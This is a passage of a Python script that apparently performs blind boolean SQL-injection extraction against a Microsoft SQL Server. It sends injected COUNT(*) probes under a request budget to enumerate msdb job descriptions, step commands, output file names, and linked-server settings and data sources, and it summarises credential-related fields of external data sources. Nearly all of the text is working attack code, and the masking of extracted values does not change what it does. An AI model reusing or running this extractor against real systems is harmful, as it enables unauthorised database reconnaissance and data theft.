                extract_min_str(dd, '[msdb].dbo.sysjobs', 'description', 'jobsdesc', cap=24,
                                extra='description IS NOT NULL AND LEN(description)>0', stop_at=_dstop)
            dp0 = dd.get('prefix') or ''
            print('JOBS_DESC ' + json.dumps({'len': dd.get('len'), 'prefix_len': len(dp0),
                                             'head8': ((dp0[:8] + '***') if dp0 else None),
                                             'sha8': sha8(dp0) if dp0 else None,
                                             'verify': dd.get('verify'), 'done': dd.get('done')}))
            smnode = m3.get('smname')
            if smnode is None:
                smnode = ndef(33); smnode['hi'] = 64; m3['smname'] = smnode; save_state()
            print('SMNAME_SKIP ' + json.dumps({'len': smnode.get('len'), 'prefix': smnode.get('prefix')}))
            # 4b4. intent 19479 run3: linked server / step_name / jobs desc / output_file_name
            m4 = state['msdb2'].get('r3')
            if not isinstance(m4, dict):
                m4 = {}; state['msdb2']['r3'] = m4; save_state()
            lsv = m4.setdefault('ls_ver', {})
            if not lsv.get('done') and lsnode.get('verify') and lsnode.get('name'):
                lsv['done'] = True; lsv['hit'] = 'T'; lsv['name'] = lsnode.get('name'); save_state()
                print('R3_LSVER T ' + str(lsv.get('name')))
            if not lsv.get('done') and not lsv.get('hit') and N < BUDGET - 3:
                r = probe_bool("(SELECT COUNT(*) FROM sys.servers WHERE is_linked=1 AND name=N'TEST_LINK')>0", 'r3_lsver')
                lsv['done'] = True; lsv['hit'] = b2c(r); save_state()
                print('R3_LSVER ' + str(lsv.get('hit')))
            if lsv.get('hit') == 'T':
                lq = "sys.servers WHERE is_linked=1 AND name=N'%s'" % esc(lsv.get('name') or 'TEST_LINK')
                for fl, fq in [('remote_login', "is_remote_login_enabled=1"),
                               ('data_access', "is_data_access_enabled=1"),
                               ('rpc_out', "is_rpc_out_enabled=1")]:
                    if fl in m4.setdefault('ls_flags', {}) or N >= BUDGET - 3:
                        continue
                    r = probe_bool("(SELECT COUNT(*) FROM %s AND %s)>0" % (lq, fq), 'r3_ls_' + fl)
                    m4['ls_flags'][fl] = b2c(r); save_state()
                    print('R3_LS_%s %s' % (fl.upper(), m4['ls_flags'][fl]))
                for kw in ['sql', 'server', '1433', '\\', '.', 'local', '192.', '10.', 'noble', 'mssql']:
                    if kw in m4.setdefault('ls_ds_kw', {}) or N >= BUDGET - 3:
                        continue
                    pat = '%' + kw.replace("'", "''") + '%'
                    r = probe_bool("(SELECT COUNT(*) FROM %s AND data_source LIKE N'%s')>0" % (lq, pat), 'r3_ls_dskw')
                    m4['ls_ds_kw'][kw] = b2c(r); save_state()
                for pv in ['MSOLEDBSQL', 'SQLNCLI', 'SQLNCLI11', 'SQLOLEDB']:
                    if pv in m4.setdefault('ls_prov', {}) or N >= BUDGET - 3:
                        continue
                    r = probe_bool("(SELECT COUNT(*) FROM %s AND provider LIKE N'%%%s%%')>0" % (lq, pv), 'r3_ls_prov')
                    m4['ls_prov'][pv] = b2c(r); save_state()
                lsd = m4.setdefault('ls_ds', ndef(24))
                if not lsd.get('done') and not lsd.get('err') and N < BUDGET - 2:
                    lq2 = esc(lsv.get('name') or 'TEST_LINK')
                    extract_min_str(lsd, 'sys.servers', 'data_source', 'lsds', cap=16,
                                    extra="is_linked=1 AND name=N'%s'" % lq2, stop_at=BUDGET - 1)
                lp0 = lsd.get('prefix') or ''
                print('LS_DS ' + json.dumps({'len': lsd.get('len'), 'prefix_len': len(lp0),
                                              'head8': ((lp0[:8] + '***') if lp0 else None),
                                              'sha8': sha8(lp0) if lp0 else None,
                                              'verify': lsd.get('verify'), 'done': lsd.get('done')}))
                print('R3_LSEXTRA ' + json.dumps({k: m4.get(k) for k in ('ls_flags', 'ls_ds_kw', 'ls_prov')}))
            for kw in ['backup', 'database', 'sql', 'subplan', 'full', 'diff', 'log', 'maintenance',
                       'script', 'verify', 'check', 'job', 'mail', 'copy', 'file', 'power']:
                if kw in m4.setdefault('step_kw', {}) or N >= BUDGET - 3:
                    continue
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND step_name LIKE N'%%%s%%')>0" % (
                    sub, kw.replace("'", "''")), 'r3_stepkw')
                m4['step_kw'][kw] = b2c(r); save_state()
            print('R3_STEPKW ' + json.dumps(m4.get('step_kw')))
            for kw in ['backup', 'database', 'subplan', 'maintenance', 'full', 'diff']:
                if kw in m4.setdefault('desc_kw', {}) or N >= BUDGET - 3:
                    continue
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobs WHERE description LIKE N'%%%s%%')>0" % kw,
                               'r3_desckw')
                m4['desc_kw'][kw] = b2c(r); save_state()
            print('R3_DESCKW ' + json.dumps(m4.get('desc_kw')))
            if 'out_nn' not in m4 and N < BUDGET - 3:
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE output_file_name IS NOT NULL AND LEN(output_file_name)>0)>0", 'r3_outnn')
                m4['out_nn'] = b2c(r); save_state()
                print('R3_OUTNN ' + str(m4.get('out_nn')))
            if m4.get('out_nn') == 'T':
                for kw in ['C:', '\\', '.txt', '.log', 'sql']:
                    if kw in m4.setdefault('out_kw', {}) or N >= BUDGET - 3:
                        continue
                    r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE output_file_name LIKE N'%%%s%%')>0" % kw.replace("'", "''"),
                                   'r3_outkw')
                    m4['out_kw'][kw] = b2c(r); save_state()
                print('R3_OUTKW ' + json.dumps(m4.get('out_kw')))
            for fk, fq in [('jets_gt1', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobs)>1"),
                           ('jenabled', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobs WHERE enabled=1)>0"),
                           ('jdisabled', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobs WHERE enabled=0)>0"),
                           ('db_nonmaster', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND database_name<>N'master')>0" % sub)]:
                if fk in m4 or N >= BUDGET - 3:
                    continue
                r = probe_bool(fq, 'r3_' + fk)
                m4[fk] = b2c(r); save_state()
                print('R3_%s %s' % (fk.upper(), m4[fk]))
            for kw in CMD_KW2:
                if kw in cmd['kw'] or N >= BUDGET - 2:
                    continue
                pat = '%' + kw.replace("'", "''") + '%'
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND command LIKE N'%s')>0" % (sub, pat), 'cmd_kw2')
                cmd['kw'][kw] = b2c(r); save_state()
            print('CMD_KW2 ' + json.dumps({k: cmd['kw'].get(k) for k in CMD_KW2 if k in cmd['kw']}))

            if len(cmd.get('prefix') or '') >= cmd.get('cap', 40):
                cmd['done'] = True; save_state()
            print('CMD_PREFIX ' + json.dumps({'len': len(cmd.get('prefix') or ''),
                                              'head': (cmd.get('prefix') or '')[:16],
                                              'sha8': sha8(cmd.get('prefix'))}))
        elif cmd.get('odd'):
            print('CMD_ODD_SET')

    state['finished'] = True
    save_state()
except StopRun as e:
    print('STOPRUN', e.reason)

# ---------------- summary ----------------
def _n(o):
    return {'name': o.get('name'), 'prefix': o.get('prefix'), 'len': o.get('len'),
            'verify': o.get('verify'), 'done': o.get('done'), 'err': o.get('err')}


dbsum = {}
for db in KNOWN_DBS:
    d = state['dbs'].get(db) or {}
    dbsum[db] = {'eds': d.get('eds'), 'dsc': d.get('dsc'),
                 'eds_cred': d.get('eds_cred'), 'eds_dscred': d.get('eds_dscred')}

dsisum = {}
for db, di in state.get('dsinfo', {}).items():
    r = {'name': di.get('name', {}).get('name'),
         'name_prefix': di.get('name', {}).get('prefix'),
         'name_len': di.get('name', {}).get('len'),
         'name_verify': di.get('name', {}).get('verify'),
         'type': di.get('type')}
    lo = di.get('loc') or {}
    lp = lo.get('prefix') or ''
    r['loc_len'] = lo.get('len')
    r['loc_prefix_len'] = len(lp)
    r['loc_sha8'] = sha8(lp) if lp else None
    r['loc_head8'] = (lp[:8] + '***') if lp else None
    if di.get('dsc_name'):
        r['dsc_name'] = di['dsc_name'].get('name')
        r['dsc_name_len'] = di['dsc_name'].get('len')
    dsisum[db] = r

cp = state['cmd'].get('prefix') or ''
summ = {
    'run_seq': RUN_SEQ,
    'gate': state.get('gate'),
    'msdb': state.get('msdb'),
    'names': {k: _n(v) for k, v in state.get('names', {}).items()},
    'cmd': {'kw': state['cmd'].get('kw'),
            'cands_tried_n': len(state['cmd'].get('cands_tried') or []),
            'prefix_len': len(cp),
            'prefix_head16': (cp[:16] + ('...' if len(cp) > 16 else '')) if cp else None,
            'prefix_sha8': sha8(cp) if cp else None,
            'done': state['cmd'].get('done'),
            'odd': state['cmd'].get('odd')},
    'dbs': dbsum,
    'dsinfo': dsisum,
    'err500_n': len(state.get('err500') or []),
    'finished': state.get('finished'),
}
_m2 = state.get('msdb2') or {}
_sn2 = _m2.get('stepname') or {}
_lsn = ((_m2.get('r2') or {}).get('lsname')) or {}
_m4 = _m2.get('r3') or {}
_jd = _m2.get('jobs_desc') or {}
_ld = _m4.get('ls_ds') or {}
def _maskv(o):
    _p = o.get('prefix') or ''
    return {'len': o.get('len'), 'prefix_len': len(_p),
            'head8': ((_p[:8] + '***') if _p else None),
            'sha8': sha8(_p) if _p else None,
            'verify': o.get('verify'), 'done': o.get('done'), 'err': o.get('err')}
summ['msdb2'] = {
    'stepname': {'len': _sn2.get('len'), 'prefix': _sn2.get('prefix'), 'verify': _sn2.get('verify'),
                 'done': _sn2.get('done'), 'pslen_ok': _sn2.get('pslen_ok')},
    'lsname': {'len': _lsn.get('len'), 'prefix': _lsn.get('prefix'), 'name': _lsn.get('name'),
               'verify': _lsn.get('verify'), 'done': _lsn.get('done'),
               'cands_tried': _lsn.get('cands_tried')},
    'jobs_desc': _maskv(_jd), 'ls_ds': _maskv(_ld), 'r3': _m4,
}
print('SUMMARY_RUN_SEQ %d' % RUN_SEQ)
print('STATE_JSON ' + json.dumps(summ, ensure_ascii=False))
print('DONE')
